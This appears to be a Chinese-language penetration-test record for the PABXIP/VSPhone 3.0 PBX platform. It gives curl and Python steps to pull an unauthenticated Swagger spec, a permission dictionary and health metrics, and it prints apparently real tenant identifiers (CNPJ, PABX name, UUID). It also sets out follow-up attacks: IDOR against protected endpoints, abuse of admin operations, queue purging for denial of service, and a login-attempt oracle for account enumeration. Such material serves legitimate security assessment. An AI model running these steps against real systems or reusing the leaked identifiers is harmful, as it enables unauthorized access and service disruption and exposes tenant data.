# PABXIP / VSPhone 3.0 —— 未授权文档面与健康面泄露（可复现记录）

产品指纹：登录页 title「PABXIP - Login」，JSF ViewState，静态资源 `primefaces&v=7.0`、`omnifaces&v=3.3`，
外层 nginx/1.20.1，API 根路径 `/services/rest`，认证方式为 JWT Bearer（Swagger 描述里明写
"Autenticação via JWT Bearer Token"）。

结论：**文档面 + i18n + health 子集没有鉴权**；业务数据面有鉴权（401）。
定级 medium（信息泄露），价值在于端点地图 + 租户标识符。

---

## 0. 前置条件

- 目标公网可达 443（本例只开 80/443，DB/RabbitMQ/AMI 均在内网侧，不可直连）。
- 零账号、零 Cookie、零 Authorization、零自定义头。
- 本机若有 HTTP 代理 / fake-ip，`curl` 必须加 `--noproxy '*'`，否则代理页会造出假 200/假 JSON。
- 直连被 RST 时用 python `socket + ssl`，显式 `server_hostname=<TARGET>`（SNI 用 IP 也成立）。

---

## 1. 一击定性：Swagger 全量规范匿名可读

```http
GET /services/rest/swagger.json HTTP/1.1
Host: <TARGET>
Connection: close
```

实测回显（节选）：

```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 245328

{"swagger":"2.0",
 "info":{"description":"API REST para gerenciamento de PABX IP, ... Autenticação via JWT Bearer Token.",
         "version":"3.0.0","title":"PABXIP Rest API"},
 "basePath":"/services/rest",
 "paths":{ ... }
}
```

`paths` 共 **156 个操作**，覆盖：

| 前缀 | 内容 |
|---|---|
| `/agente/*` | discar、pausar、deslogar、assumir（坐席状态机） |
| `/ramal/{empresa}/{ramal}` | 分机 |
| `/fila` | 队列 |
| `/gravacao` | 录音 |
| `/empresa/provisionar` | **租户开通** |
| `/debug/enable/{className}` | **运行时开启 debug** |
| `/cache/clear-all` | **清缓存** |
| `/health/rabbitmq/queue/{nome}/purge` | **清 MQ 队列** |

解析命令（判定成立必须四要素齐全：200 / 200KB 级 / 能 json.load / title 匹配）：

```bash
curl -sk --noproxy '*' -o sw.json "https://<TARGET>/services/rest/swagger.json"
python3 - <<'PY'
import json
d = json.load(open("sw.json"))
print(d["info"]["title"], d["info"]["version"], d["basePath"])
print("paths:", len(d["paths"]), "ops:", sum(len(v) for v in d["paths"].values()))
PY
```

---

## 2. 全量权限 / 功能字典

```http
GET /api/i18n/pt_BR HTTP/1.1
Host: <TARGET>
Connection: close
```

实测：`HTTP/1.1 200 OK`，216024B，键全部是权限点：

```json
{"permissao.cdr_auxiliar":"Relatório CDR auxiliar",
 "permissao.acao.criar":"Criar", ...}
```

用途：把 `permissao.*` 抽出来当后台功能清单，反推角色模型与可调用的 REST 操作，
比盲字典爆破省数量级。

```bash
curl -sk --noproxy '*' -o i18n.json "https://<TARGET>/api/i18n/pt_BR"
python3 -c 'import json;d=json.load(open("i18n.json"));ks=[k for k in d if k.startswith("permissao")];print(len(ks));print("\n".join(sorted(ks)[:40]))'
```

---

## 3. health/metrics —— 租户 CNPJ、PABX 名、pabx_uuid 泄露（最高价值）

```http
GET /services/rest/health/metrics HTTP/1.1
Host: <TARGET>
Connection: close
```

实测：`200 OK`，6076B，Prometheus 文本：

```
# HELP pabxip_db_pool_active Conexoes ativas no pool
pabxip_db_pool_active{datasource="pabxipDS"} 0
pabxip_asterisk_ami_reachable{empresa="<CNPJ>",pabx="<PABX_NAME>",pabx_uuid="<UUID>"} 0
pabxip_asterisk_ramais_cadastrados{empresa="<CNPJ>",pabx="<PABX_NAME>"} 2
pabxip_jvm_uptime_seconds 3125232.6780
```

（本例实际值：`empresa=15175338000151`、`pabx=ASTERISK-V3-HOMOLOGA`、
`pabx_uuid=3619384d-6a9d-441f-a971-7a2341667786`、`datasource=pabxipDS`。）

为什么值钱：

- `pabx_uuid` → 直接撞 `/services/rest/pabx/{uuid}`、`/services/rest/trunk-monitoring/pabx/{uuid}` 等受保护端点做 IDOR。
- `empresa`(CNPJ) → 撞 `/services/rest/provision/{empresa}/{cfg}`，本例已被识别（返回非 401）。
- `datasource`、AMI 可达性、JVM uptime → 判断环境是 homolog 还是 prod、判断最近是否重启（窗口期判定）。

## 3b. health/dlq —— 内部队列拓扑

```http
GET /services/rest/health/dlq HTTP/1.1
Host: <TARGET>
Connection: close
```

实测：`200 OK`，208B：

```json
{"dlqs":{"vsphone-cdr-unprocessed":0,"vsphone-queuelog-unprocessed":0,
         "vsphone-uralog-unprocessed":0,"vsphone-callback-unprocessed":0,
         "agente-ia.atendimento-unprocessed":0},
 "totalUnprocessed":0,"status":"ok"}
```

泄露内部业务队列命名（CDR / queuelog / uralog / callback / agente-ia），
可用于推断 ETL 与计费链路，以及配合 `/health/rabbitmq/queue/{nome}/purge` 做拒服测试。

---

## 4. 辅助信息面

```http
GET /services/rest/pabxip/versao        -> 200 "3.0.25501_5e6d0961-1"
GET /services/rest/login/sso-check      -> 200 {"ssoEnabled":true}
POST /services/rest/login               -> 401 {"erro":"CREDENCIAIS_INVALIDAS","tentativasRestantes":9}
GET /keycloak/iniciar?origin=agente     -> 302 到外部 IdP
```

Keycloak 302 实测：

```
Location: https://authenticator.<VENDOR_DOMAIN>/realms/<REALM>/protocol/openid-connect/auth
          ?client_id=VSPhone3
          &redirect_uri=https%3A%2F%2F<TARGET>%2Fkeycloak%2Fcallback&state=...
```

泄露外部 IdP 域名、realm、client_id —— 供应链与钓鱼线索，也是判断「认证委派到厂商侧」的依据。

登录接口的两个细节：

1. 匿名可调用，未鉴权。
2. 失败响应带 `tentativasRestantes`（剩余尝试次数）→ 精确的存在性/锁定时序 oracle；
   可用极低请求量判断账号是否存在与锁定状态，**不要拿来跑字典**。

---

## 5. 必须做的对照（定级与防夸大）

```bash
for p in /services/rest/ramal/1/1000 /services/rest/usuario/permissoes /services/rest/; do
  printf '%-40s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "https://<TARGET>$p"
done
```

实测：三条全部 `401`、0 字节。

结论表述必须是：**「health 与文档子集缺失鉴权」**，
不是「全站未授权」——后者会被复测打脸。

---

## 6. 失败 / 误报常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 200 + HTML | 本机代理 / fake-ip 返回代理页 | 加 `--noproxy '*'`，并强制 `json.load` 校验 |
| 403 / RST | WAF、地域或 IP 白名单 | 换出口；或 python `socket+ssl` 直连并设 SNI |
| `swagger.json` 401 | 该实例关闭文档面 | 只打 `/health/metrics`、`/health/dlq`，同样成立 |
| 认为数据库可打 | metrics 里有 datasource 名 ≠ 端口可达 | 先端口扫描；本例仅 80/443 开放 |
| 登录接口 401 就放弃 | 漏看 `tentativasRestantes` 与 `erro` 字段 | 记录 oracle 价值，不做爆破 |

---

## 7. 沉淀出的后续靶点（拿到地图之后怎么用）

1. 从 swagger.json 抽「写/管理类」操作，按风险排序：
   `provisionar` → `debug/enable/{className}` → `cache/clear-all` →
   `health/rabbitmq/queue/{nome}/purge` → `gravacao`。
2. 用 `pabx_uuid` / `empresa` 对上述路径做**授权缺失**与 **IDOR** 测试
   （正常应 401/403，若返回 200 且带业务体即为新漏洞）。
3. 用 i18n 的 `permissao.*` 反推角色，尝试低权限账号越权（需要先解决登录）。
4. `/keycloak/iniciar` 的 client_id + redirect_uri 组合检查 IdP 侧是否做了严格 redirect 校验。